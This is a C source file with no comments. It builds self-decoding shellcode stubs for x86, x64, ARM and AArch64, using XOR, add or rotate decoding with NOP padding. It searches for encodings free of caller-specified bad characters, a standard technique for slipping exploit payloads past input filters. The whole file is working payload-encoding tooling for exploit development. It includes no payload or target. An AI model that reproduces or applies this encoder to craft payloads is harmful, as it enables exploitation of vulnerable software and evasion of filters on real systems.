#include <string.h>

#include "bytebuf.h"
#include "encode.h"

static int scanbad(const struct bytebuf *b, const unsigned char *bad, size_t badn)
{
    size_t i;
    for (i = 0; i < b->size; i++) {
        if (badcharhit(bad, badn, b->data[i]))
            return 1;
    }
    return 0;
}

static int pushword(struct bytebuf *b, unsigned int w)
{
    if (bbpush(b, (unsigned char)(w & 0xff)) != 0)
        return -1;
    if (bbpush(b, (unsigned char)((w >> 8) & 0xff)) != 0)
        return -1;
    if (bbpush(b, (unsigned char)((w >> 16) & 0xff)) != 0)
        return -1;
    if (bbpush(b, (unsigned char)((w >> 24) & 0xff)) != 0)
        return -1;
    return 0;
}

static int lenformx86(size_t len, unsigned char submodrm, const unsigned char *bad,
                      size_t badn, unsigned char *k1, unsigned char *k2)
{
    unsigned int k;
    if (!badcharhit(bad, badn, (unsigned char)(len & 0xff)))
        return 0;
    for (k = len + 1; k <= 255; k++) {
        *k1 = (unsigned char)k;
        *k2 = (unsigned char)(k - len);
        if (!badcharhit(bad, badn, *k1) && !badcharhit(bad, badn, *k2))
            return 1;
    }
    (void)submodrm;
    return -3;
}

static int emitx86(const char *op, unsigned char key, size_t len,
                   const unsigned char *bad, size_t badn, struct bytebuf *out,
                   int x64)
{
    struct bytebuf b;
    int isrot = strcmp(op, "rot") == 0;
    int isadd = strcmp(op, "add") == 0;
    unsigned char k1 = 0, k2 = 0;
    int lenform;
    size_t pop_addr, body_addr, jne_addr, call_addr;
    int pad;
    unsigned char bodyop = isadd ? 0x28 : 0x30;
    unsigned char modrm = x64 ? 0x07 : 0x03;
    unsigned char decop = isrot ? 0xca : 0xc9;
    unsigned char submodrm = isrot ? 0xea : 0xe9;
    unsigned char s0, s1, s2;
    unsigned char j0, j1, j2;
    int sc, jc;
    int padcount;

    if (len == 0 || len > 255)
        return -3;
    if (badcharhit(bad, badn, key))
        return -1;
    if (x64) {
        s0 = 0x48;
        s1 = 0x89;
        s2 = isrot ? 0xfb : 0xfa;
        j0 = 0xff;
        j1 = isrot ? 0xe3 : 0xe2;
        j2 = 0;
        sc = 3;
        jc = 2;
    } else {
        s0 = 0x89;
        s1 = isrot ? 0xd8 : 0xda;
        s2 = 0;
        j0 = 0xff;
        j1 = isrot ? 0xe0 : 0xe2;
        j2 = 0;
        sc = 2;
        jc = 2;
    }
    lenform = lenformx86(len, submodrm, bad, badn, &k1, &k2);
    if (lenform < 0)
        return -1;
    for (padcount = 0; padcount <= 200; padcount++) {
        bbinit(&b);
        if (bbpush(&b, 0xeb) != 0 || bbpush(&b, 0) != 0)
            goto fail;
        pop_addr = b.size;
        if (bbpush(&b, x64 ? 0x5f : 0x5b) != 0)
            goto fail;
        if (bbpush(&b, s0) != 0)
            goto fail;
        if (sc > 1 && bbpush(&b, s1) != 0)
            goto fail;
        if (sc > 2 && bbpush(&b, s2) != 0)
            goto fail;
        if (bbpush(&b, isrot ? 0xb1 : 0xb0) != 0 || bbpush(&b, key) != 0)
            goto fail;
        if (!isrot && bbpush(&b, 0xb1) != 0)
            goto fail;
        if (isrot && bbpush(&b, 0xb2) != 0)
            goto fail;
        if (lenform == 0) {
            if (bbpush(&b, (unsigned char)(len & 0xff)) != 0)
                goto fail;
        } else {
            if (bbpush(&b, k1) != 0 || bbpush(&b, 0x80) != 0 ||
                bbpush(&b, submodrm) != 0 || bbpush(&b, k2) != 0)
                goto fail;
        }
        body_addr = b.size;
        if (bbpush(&b, isrot ? 0xd2 : bodyop) != 0 || bbpush(&b, isrot ? (x64 ? 0x0f : 0x0b) : modrm) != 0)
            goto fail;
        if (bbpush(&b, x64 ? 0x48 : 0x43) != 0)
            goto fail;
        if (x64 && bbpush(&b, 0xff) != 0)
            goto fail;
        if (x64 && bbpush(&b, 0xc7) != 0)
            goto fail;
        if (bbpush(&b, 0xfe) != 0 || bbpush(&b, decop) != 0)
            goto fail;
        jne_addr = b.size;
        if (bbpush(&b, 0x75) != 0)
            goto fail;
        if (bbpush(&b, (unsigned char)(body_addr - (jne_addr + 2))) != 0)
            goto fail;
        if (bbpush(&b, j0) != 0)
            goto fail;
        if (bbpush(&b, j1) != 0)
            goto fail;
        if (jc > 2 && bbpush(&b, j2) != 0)
            goto fail;
        for (pad = 0; pad < padcount; pad++) {
            if (bbpush(&b, 0x90) != 0)
                goto fail;
        }
        call_addr = b.size;
        {
            long rel = (long)pop_addr - (long)(call_addr + 5);
            if (bbpush(&b, 0xe8) != 0 ||
                bbpush(&b, (unsigned char)(rel & 0xff)) != 0 ||
                bbpush(&b, (unsigned char)((rel >> 8) & 0xff)) != 0 ||
                bbpush(&b, (unsigned char)((rel >> 16) & 0xff)) != 0 ||
                bbpush(&b, (unsigned char)((rel >> 24) & 0xff)) != 0)
                goto fail;
        }
        b.data[1] = (unsigned char)(call_addr - 2);
        if (!scanbad(&b, bad, badn)) {
            if (bbappend(out, b.data, b.size) != 0)
                goto fail;
            bbfree(&b);
            return 0;
        }
        bbfree(&b);
    }
    return -1;
fail:
    bbfree(&b);
    return -1;
}

static int emitarm(const char *op, unsigned char key, size_t len,
                   const unsigned char *bad, size_t badn, struct bytebuf *out)
{
    struct bytebuf b;
    int isrot = strcmp(op, "rot") == 0;
    int isadd = strcmp(op, "add") == 0;
    unsigned int words[80];
    size_t nwords = 0;
    unsigned int k1 = 0, k2 = 0;
    int lenform;
    size_t loop_word, op_word, bne_word;
    long q;
    unsigned int off;
    size_t padcount;
    size_t i;

    if (len == 0 || len > 255)
        return -3;
    if (isrot) {
        unsigned int sh = key & 7;
        unsigned char rb0 = (unsigned char)(0x63u | ((sh & 1u) << 7));
        unsigned char rb1 = (unsigned char)(0x20u | (sh >> 1));
        unsigned char lb0 = (unsigned char)(0x03u | (((8u - sh) & 1u) << 7));
        unsigned char lb1 = (unsigned char)(0x30u | ((8u - sh) >> 1));
        if (badcharhit(bad, badn, rb0) || badcharhit(bad, badn, rb1) ||
            badcharhit(bad, badn, lb0) || badcharhit(bad, badn, lb1))
            return -1;
    } else if (badcharhit(bad, badn, key)) {
        return -1;
    }
    if (!badcharhit(bad, badn, (unsigned char)(len & 0xff)))
        lenform = 0;
    else {
        unsigned int k;
        lenform = -1;
        for (k = len + 1; k <= 255; k++) {
            if (!badcharhit(bad, badn, (unsigned char)k) &&
                !badcharhit(bad, badn, (unsigned char)(k - len))) {
                k1 = k;
                k2 = k - (unsigned int)len;
                lenform = 1;
                break;
            }
        }
        if (lenform < 0)
            return -3;
    }
    for (padcount = 0; padcount <= 60; padcount++) {
        nwords = 0;
        loop_word = 3 + (size_t)(lenform == 1 ? 1 : 0);
        words[nwords++] = 0;
        words[nwords++] = (lenform == 0) ? (0xE3A01000u | (unsigned int)len)
                                         : (0xE3A11000u | k1);
        if (lenform == 1)
            words[nwords++] = 0xE2411000u | k2;
        words[nwords++] = 0xE1A05004u;
        loop_word = nwords;
        words[nwords++] = 0xE4D43001u;
        op_word = nwords;
        if (isrot) {
            unsigned int sh = key & 7;
            words[nwords++] = 0xE1A02000u | (sh << 7) | 0x63u;
            words[nwords++] = 0xE1A03000u | ((8u - sh) << 7) | 0x03u;
            words[nwords++] = 0xE1833002u;
        } else if (isadd) {
            words[nwords++] = 0xE2433000u | key;
        } else {
            words[nwords++] = 0xE2233000u | key;
        }
        (void)op_word;
        words[nwords++] = 0xE5443001u;
        words[nwords++] = 0xE2511001u;
        bne_word = nwords;
        q = (long)loop_word - (long)(bne_word + 2);
        words[nwords++] = 0x1A000000u | ((unsigned long)q & 0xFFFFFFu);
        words[nwords++] = 0xE1A0F005u;
        for (i = 0; i < padcount; i++)
            words[nwords++] = 0xE1A06006u;
        off = (unsigned int)(nwords * 4) - 8;
        if (off > 255)
            return -1;
        words[0] = 0xE28F4000u | off;
        bbinit(&b);
        for (i = 0; i < nwords; i++) {
            if (pushword(&b, words[i]) != 0) {
                bbfree(&b);
                return -1;
            }
        }
        if (!scanbad(&b, bad, badn)) {
            if (bbappend(out, b.data, b.size) != 0) {
                bbfree(&b);
                return -1;
            }
            bbfree(&b);
            return 0;
        }
        bbfree(&b);
    }
    return -1;
}

static int emitaarch64(const char *op, unsigned char key, size_t len,
                       const unsigned char *bad, size_t badn, struct bytebuf *out)
{
    struct bytebuf b;
    int isrot = strcmp(op, "rot") == 0;
    int isadd = strcmp(op, "add") == 0;
    unsigned int words[9];
    unsigned int opword;
    size_t nwords;
    size_t loop_word;
    size_t bne_word;
    long q;
    size_t padcount;
    size_t i;

    if (len == 0 || len > 255)
        return -3;
    if (badcharhit(bad, badn, (unsigned char)(len >> 3)) ||
        badcharhit(bad, badn, (unsigned char)(((len & 7) << 5) | 0x0Bu)))
        return -3;
    if (isrot) {
        unsigned int d = key & 7;
        unsigned char eb1;
        if (key < 1 || key > 7)
            return -1;
        eb1 = (unsigned char)((d << 2) | 1u);
        if (badcharhit(bad, badn, eb1))
            return -1;
        opword = 0x138B0000u | (((d << 2) | 1u) << 8) | 0x6Bu;
        nwords = 8;
        loop_word = 3;
        bne_word = 7;
    } else {
        unsigned char kb0 = (unsigned char)(((key & 7) << 5) | 0x09u);
        unsigned char kb1 = (unsigned char)(key >> 3);
        if (badcharhit(bad, badn, kb0) || badcharhit(bad, badn, kb1))
            return -1;
        if (isadd)
            opword = 0x4B09016Bu;
        else
            opword = 0x4A0B012Bu;
        nwords = 9;
        loop_word = 4;
        bne_word = 8;
    }
    q = (long)loop_word - (long)bne_word;
    words[0] = 0;
    if (isrot) {
        words[1] = 0x52800000u | ((unsigned int)len << 5) | 0x0Bu;
        words[2] = 0x8B0B0109u;
        words[3] = 0x3840150Bu;
        words[4] = opword;
        words[5] = 0x381FF10Bu;
        words[6] = 0xEB09011Fu;
    } else {
        words[1] = 0x52800000u | ((unsigned int)key << 5) | 0x09u;
        words[2] = 0x52800000u | ((unsigned int)len << 5) | 0x0Bu;
        words[3] = 0x8B0B0109u;
        words[4] = 0x3840150Bu;
        words[5] = opword;
        words[6] = 0x381FF10Bu;
        words[7] = 0xEB09011Fu;
    }
    words[nwords - 1] = 0x54000001u | (((unsigned long)q & 0x7FFFFu) << 5);
    for (padcount = 0; padcount <= 2600; padcount++) {
        unsigned int off = (unsigned int)((nwords + padcount) * 4);
        words[0] = 0x10000000u | ((off >> 2) << 5) | 0x08u;
        bbinit(&b);
        for (i = 0; i < nwords; i++) {
            if (pushword(&b, words[i]) != 0) {
                bbfree(&b);
                return -1;
            }
        }
        for (i = 0; i < padcount; i++) {
            if (pushword(&b, 0xD503201Fu) != 0) {
                bbfree(&b);
                return -1;
            }
        }
        if (!scanbad(&b, bad, badn)) {
            if (bbappend(out, b.data, b.size) != 0) {
                bbfree(&b);
                return -1;
            }
            bbfree(&b);
            return 0;
        }
        bbfree(&b);
    }
    return -1;
}

int stubemit(const char *arch, const char *op, unsigned char key, size_t len,
             const unsigned char *bad, size_t badn, struct bytebuf *out)
{
    if (!arch || !op)
        return -1;
    if (strcmp(arch, "x86") == 0)
        return emitx86(op, key, len, bad, badn, out, 0);
    if (strcmp(arch, "x64") == 0)
        return emitx86(op, key, len, bad, badn, out, 1);
    if (strcmp(arch, "arm") == 0)
        return emitarm(op, key, len, bad, badn, out);
    if (strcmp(arch, "aarch64") == 0)
        return emitaarch64(op, key, len, bad, badn, out);
    return -1;
}
